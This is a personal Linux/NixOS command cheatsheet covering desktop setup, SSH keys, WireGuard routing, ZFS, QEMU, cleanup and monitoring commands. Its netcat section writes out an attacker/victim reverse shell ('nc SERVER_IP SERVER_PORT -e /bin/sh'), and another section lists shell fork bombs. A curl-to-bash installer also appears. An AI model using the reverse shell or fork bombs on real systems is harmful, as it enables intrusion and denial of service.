# [cheatsheet](./README.md)

- `Ctrl+Alt+Delete` to force systemd shutdown
- `Alt+PrtSc h` to print SysRq help to dmesg

## desktop

### plasma

- `kioclient exec <file>.desktop`
- [windows aero theme](https://github.com/nyakase/aerothemeplasma-nix) for lulz
  - `nix run --override-input nixpkgs nixpkgs github:nyakase/aerothemeplasma-nix#nixosConfigurations.atp.config.system.build.vm --log-format internal-json |& rom`

### waydroid

- <https://wiki.nixos.org/wiki/Waydroid#Installation>
  - `sudo waydroid init`
    - you can download OTA images located in `/var/lib/waydroid/waydroid.cfg` manually
    - extract them to `/var/lib/waydroid/images/`
    - and edit `waydroid.cfg` accordingly (set datetime variables)
- <https://wiki.nixos.org/wiki/Waydroid#Mount_host_directories>
  - mount dirs
    - `sudo waydroid shell mkdir /data/adb/modules/<module_id>`
    - `/home/$USER/Projects/<module_id>` host
    - `/home/$USER/.local/share/waydroid/data/adb/modules/<module_id>` waydroid
- props
  - `waydroid prop set persist.waydroid.multi_windows true`
    - funny, uses android windowed mode
  - `waydroid prop set persist.waydroid.width 480`
  - `waydroid prop set persist.waydroid.height 800`

### parsec on non-plasma

```shell
export WIDTH=2560
export HEIGHT=1440
export FPS=144
gamescope --backend sdl --fullscreen --grab --force-grab-cursor --hide-cursor-delay 3000 --expose-wayland --rt \
  --output-width $WIDTH --output-height $HEIGHT \
  --nested-width $WIDTH --nested-height $HEIGHT --nested-refresh $FPS \
  -- parsecd
```

### GPU sleep states

- d1 on amd (awake)
- `sudo setpci -s 04:00.0 CAP_PM+4.b=01`
- d3 on nvidia (sleep)
- `sudo setpci -s 01:00.0 CAP_PM+4.b=03`

## tty recovery

```shell
#? type this at the end of "linux" line in grub, just to the end in systemd-boot
systemd.debug_shell=tty1 systemd.mask=getty.target
#? import tools to recovery shell
PATH=/run/current-system/sw/bin:/run/wrappers/bin:$PATH exec zsh
```

## ssh

### [add git key](https://docs.github.com/en/authentication/connecting-to-github-with-ssh/generating-a-new-ssh-key-and-adding-it-to-the-ssh-agent?platform=linux)

```shell
ssh-keygen -t ed25519 -C "example@gmail.com"
eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519
cat ~/.ssh/id_ed25519.pub
```

<https://github.com/settings/keys>

### generate and upload SSH

```shell
key_file=~/.ssh/filename
ssh-keygen -t ed25519 -f $key_file  # -P "password" -C "comment"
ssh-copy-id -i $key_file.pub user@host
# or mkdir --parents ~/.ssh/ && editor ~/.ssh/authorized_keys
```

## apt

```shell
#? show installed https://askubuntu.com/q/2389
apt-mark showmanual
#? or better
zgrep 'Commandline: apt' /var/log/apt/history.log /var/log/apt/history.log.*.gz
#? or
zgrep --extended-regexp "Commandline: apt(|-get)" /var/log/apt/history.log*
```

## wireguard

### exclude private ips from routing through wg tunnel

```ini
[Interface]
PostUp = DEFRT=$(ip route show default | cut --delimiter=' ' --fields=2-); for NET in 192.168.0.0/16 169.254.0.0/16 172.16.0.0/12 100.64.0.0/10 10.0.0.0/8; do ip route add $NET $DEFRT protocol 127; done
PreDown = ip route flush protocol 127
#! Also allow your DNS in AllowedIPs with /32 if it's in wg network
```

[or one of the cool ways to do that](https://www.wireguard.com/netns/)

```ini
PostUp =  awg set %i fwmark 51820
PostUp =  ip -4 rule add not fwmark 51820 table 51820
PostUp =  ip -4 rule add table main suppress_prefixlength 0
PreDown = ip -4 rule del not fwmark 51820 table 51820
PreDown = ip -4 rule del table main suppress_prefixlength 0
PostUp =  ip -6 rule add not fwmark 51820 table 51820
PostUp =  ip -6 rule add table main suppress_prefixlength 0
PreDown = ip -6 rule del not fwmark 51820 table 51820
PreDown = ip -6 rule del table main suppress_prefixlength 0
```

## distrobox

```shell
# astra linux
distrobox create --name astra --image registry.astralinux.ru/astra/ubi18:latest
```

## partitions

- `sudo cfdisk /dev/...`
  - `sudo parted`
- `nix shell nixpkgs#ntfsprogs-plus --command sudo ntfsck /dev/disk/by-label/System --repair-auto`
  - `sudo ntfsfix /dev/disk/by-label/System`
- `nix shell nixpkgs#ntfsprogs-plus --command sudo ntfsclone --save-image --output - /dev/disk/by-label/System | zstd -T0 -3 -v > ./windows.ntfs.zst`

## ZFS

### mount encrypted backup

```shell
sudo zfs load-key tank/backups/ROG14/persistent

sudo mkdir --parents /mnt/backup
sudo mount --types zfs --options zfsutil,ro tank/backups/ROG14/persistent /mnt/backup

sudo zfs umount -u tank/backups/ROG14/persistent
```

### short commands

- [clear arc cache](https://netpoint-dc.com/blog/zfs-caching-arc-l2arc-linux/)
  - `sync && sudo sysctl vm/drop_caches=3`
- find corrupted data, sent with `zfs_send_corrupt_data` module param
  - `rg --text --files-with-matches --no-ignore --hidden '(?-u:\x0c\xb1\xdd\xba\xf5\x02\x00\x00)' ./`
- show storage used by datasets
  - `zfs list -o name,referenced,used,logicalused,compressratio,usedbysnapshots,available`

## git

### auto rebase fixup commit

```shell
HASH=0123456789abcdef
git commit --fixup=$HASH
git rebase --interactive --autosquash $HASH~1
```

## qemu

### QEMU console (`-monitor stdio`)

- forward TCP ports
  - `hostfwd_add user.0 tcp::22222-:2222`

### shortcuts

QEMU console is `Ctrl+Shift+2`, to return `Ctrl+Shift+1` then idk
in console to `sendkey ctrl-alt-f2`
add `-monitor stdio` to open QEMU console in terminal, where script is launching
add `-serial stdio` to open serial console in terminal, where script is launching

## bun

```shell
# cleanup
bun pm cache prune --max-age 7
```

## other commands

### [drop ram caches](https://linuxconfig.org/clear-cache-on-linux)

`sync && sudo sysctl vm/drop_caches=3`

### [download "whole" site](https://pingvinus.ru/note/wget-download-sites) ([alt](https://superuser.com/q/1672776))

```shell
# set recursion depth manually
wget --recursive --convert-links --level=7 --page-requisites --adjust-extension --no-clobber http://site.com/
# OR automatic
wget --mirror --page-requisites --adjust-extension --convert-links http://site.com/
```

### check size of files at folder

```shell
# current folder
du . --human-readable --total --max-depth=1 | sort --human-numeric-sort --reverse
# current folder with files (use apparent sizes, rather than disk usage)
du . --human-readable --all --total --max-depth=1 --apparent-size | sort --human-numeric-sort --reverse
# all files in that folder recursively
du . --human-readable --all | sort --human-numeric-sort --reverse
```

### [dos2unix4folder](https://stackoverflow.com/a/11929475/15844518)

```shell
find . -type f -print0 | xargs --null dos2unix -ic0 | xargs --null dos2unix --keep-bom
# or for git repos
git ls-files | xargs dos2unix -ic0 | xargs dos2unix --keep-bom
```

### [bleachbit clear](https://askubuntu.com/q/671798)

```shell
sudo bleachbit --list | grep --extended-regexp "[a-z0-9_\-]+\.[a-z0-9_\-]+" | grep --invert-match system.free_disk_space | xargs sudo bleachbit --clean
```

### [clean running docker containers logs (also there is logs rotating config TODO)](https://stackoverflow.com/q/41091634)

```shell
sudo sh -c "truncate --size=0 /var/lib/docker/containers/*/*-json.log"
```

### kill dead terminals

unknown source

```shell
ps aux | grep sshd | grep "\w*@pts/.*" | awk '{print $2}' | xargs kill -9
```

### [cron based autoclean](https://crontab.guru/#0_0_*_*_*)

```shell
sudo crontab -e
# ---
0 0 * * * sh -c "truncate --size=0 /var/lib/docker/containers/*/*-json.log"
0 0 * * * bleachbit --list | grep --extended-regexp "[a-z0-9_\-]+\.[a-z0-9_\-]+" | xargs bleachbit --clean
```

### linux fork bombs

```shell
# spams function calls
# shellcheck disable=SC2264
:(){ :|:& };:
# redirect yes output to "no" file
yes > no
```

### ping whole /24 subnet

```shell
subnet='192.168.1'; for i in {0..255}; do timeout 0.5 ping -c1 $subnet.$i; done
```

### send nc/netcat/croc etc

- use GNU/traditional `nc` (OpenBSD version has no `-e`)
- `nc` reverse shell
  - attacker listens `nc -vlp SERVER_PORT 2>&1 | tee -a console.log`
  - victim sends `nc SERVER_IP SERVER_PORT -e /bin/sh`
- [`nc` send file](https://superuser.com/a/98323)
  - `cat FILE_NAME | netcat SERVER_IP SERVER_PORT`
  - `nc -l -p SERVER_PORT -q 1 > FILE_NAME < /dev/null`
- [croc](https://github.com/schollz/croc)
  - `curl https://getcroc.schollz.com | bash`
    - alt with `wget --output-document=- https://getcroc.schollz.com | bash`
    - if install is [failed](https://github.com/schollz/croc/issues/765), use unpacked binary from `/tmp/` folder (it is not deleted after failed install)

### test mounted disk speed

```shell
dd if=/dev/zero of=./disk-speed-test-$(date +%Y-%m-%d'_'%H_%M_%S).img bs=100M count=10 conv=fdatasync status=progress
```

### localepreview

```shell
localepreview () {
  locale -a | grep utf8 | while read locale; do
    printf "%20s: " $locale
    LC_ALL="$locale" date +%x\ %X\ %c
  done
}
```

### check file handlers and etc

```shell
command=<command to check>
strace --trace=file --string-limit=200 \
  $command 2> ~/strace-$(date +%Y-%m-%d'_'%H_%M_%S).log

strace --trace=openat --attach <PID>

sudo fatrace . 2>&1 | grep <process or folder name>
```

### check file changes in folder

```shell
# modify,attrib,close_write,move,create,delete
inotifywait --event modify,create,delete,move --monitor --recursive ~/
inotifywait --event modify,create,delete,move --monitor --recursive ~/ @/home/$USER/{.config/Code,.config/mozilla/firefox,.cache/mozilla} @/home/$USER/.local/share/AyuGramDesktop
```

### [remove empty directories](https://stackoverflow.com/a/72176404)

```shell
find . -type d -empty -delete
fd --type=directory --type=empty --exec-batch=rmdir
```

### docker watchtower

```shell
docker run --detach \
--name watchtower \
--restart always \
--volume /var/run/docker.sock:/var/run/docker.sock \
nickfedor/watchtower --cleanup --remove-volumes
```

### [git: clone single dir](https://stackoverflow.com/questions/600079/how-do-i-clone-a-subdirectory-only-of-a-git-repository/52269934#52269934)

```shell
git clone --depth=1 --no-checkout --filter=tree:0 https://github.com/barsikus007/config && cd config && git sparse-checkout set --no-cone /nix && git checkout
#? undo
git sparse-checkout disable
```

### reload udev rules

```shell
sudo udevadm control --reload-rules && sudo udevadm trigger
```

### ffmpeg drop-in converter for davinci

```shell
ext="mp3"
for f in *."$ext"; do
  ffmpeg -i "$f" -c:v copy -codec:a libmp3lame -b:a 320k "${f%."$ext"}_tmp.$ext" && mv "${f%."$ext"}_tmp.$ext" "$f"
done
```

### monitor launched processes and filter by pname

```shell
sudo extrace | rg --line-buffered <pname>
```
